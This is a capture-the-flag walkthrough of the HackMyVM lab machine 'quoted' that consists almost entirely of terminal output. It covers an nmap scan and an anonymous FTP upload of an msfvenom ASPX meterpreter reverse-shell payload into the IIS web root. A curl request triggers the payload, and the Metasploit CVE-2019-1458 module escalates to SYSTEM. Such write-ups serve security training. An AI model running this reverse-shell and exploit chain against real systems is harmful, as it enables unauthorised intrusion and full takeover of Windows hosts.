---
date: 2025-03-15T22:18:55+08:00
title : 'HackMyVM-quoted'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.162 -p $ports -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-15 10:19 EDT
Nmap scan report for quoted-PC (192.168.31.162)
Host is up (0.00078s latency).

PORT      STATE SERVICE      VERSION
21/tcp    open  ftp          Microsoft ftpd
| ftp-syst:
|_  SYST: Windows_NT
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 10-05-24  11:16AM       <DIR>          aspnet_client
| 10-04-24  11:27PM                  689 iisstart.htm
|_10-04-24  11:27PM               184946 welcome.png
80/tcp    open  http         Microsoft IIS httpd 7.5
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/7.5
|_http-title: IIS7
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
5357/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
49157/tcp open  msrpc        Microsoft Windows RPC
MAC Address: 08:00:27:65:D9:83 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Microsoft Windows 2008|7|Vista|8.1
OS CPE: cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_7 cpe:/o:microsoft:windows_vista cpe:/o:microsoft:windows_8.1
OS details: Microsoft Windows Vista SP2 or Windows 7 or Windows Server 2008 R2 or Windows 8.1
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode:
|   2:1:0:
|_    Message signing enabled but not required
|_clock-skew: mean: -39m59s, deviation: 1h09m16s, median: 0s
|_nbstat: NetBIOS name: QUOTED-PC, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:65:d9:83 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
| smb2-time:
|   date: 2025-03-15T14:20:33
|_  start_date: 2025-03-15T14:18:22
| smb-os-discovery:
|   OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
|   OS CPE: cpe:/o:microsoft:windows_7::sp1:professional
|   Computer name: quoted-PC
|   NetBIOS computer name: QUOTED-PC\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2025-03-15T16:20:33+02:00

$ lftp 192.168.31.162 -u anonymous
```

密码:

```text
lftp anonymous@192.168.31.162:~> dir
10-05-24  11:16AM       <DIR>          aspnet_client
10-04-24  11:27PM                  689 iisstart.htm
10-04-24  11:27PM               184946 welcome.png

$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.31.187 LPORT=4444 -f aspx -o shell.aspx
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of aspx file: 3660 bytes
Saved as: shell.aspx

$ lftp 192.168.31.162 -u anonymous
```

密码:

```text
lftp anonymous@192.168.31.162:~> put shell.aspx
3660 bytes transferred

$ curl 'http://192.168.31.162/shell.aspx'
msf6 exploit(multi/handler) > exploit

[*] Started reverse TCP handler on 192.168.31.187:4444
[*] Sending stage (203846 bytes) to 192.168.31.162
[*] Meterpreter session 1 opened (192.168.31.187:4444 -> 192.168.31.162:49165) at 2025-03-15 10:41:55 -0400

 > shell
Process 328 created.
Channel 1 created.
Microsoft Windows [S r m 6.1.7601]
Telif Hakk  (c) 2009 Microsoft Corporation. T m haklar  sakl d r.

c:\windows\system32\inetsrv>

c:\Users\quoted\Desktop>type user.txt
HMV{User_Flag_Obtained}

msf6 exploit(windows/local/cve_2019_1458_wizardopium) > exploit

[*] Started reverse TCP handler on 192.168.31.187:4445
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable.
[*] Triggering the exploit...
[*] Launching msiexec to host the DLL...
[+] Process 308 launched.
[*] Reflectively injecting the DLL into 308...
[*] Sending stage (203846 bytes) to 192.168.31.162
[+] Exploit finished, wait for (hopefully privileged) payload execution to complete.
[*] Meterpreter session 2 opened (192.168.31.187:4445 -> 192.168.31.162:49166) at 2025-03-15 10:48:24 -0400

 > shell

c:\windows\system32\inetsrv>chcp 65001
c:\windows\system32\inetsrv>whoami
nt authority\system

c:\Users\Administrator\Desktop>type root.txt
HMV{Elevated_Shell_Again}
```
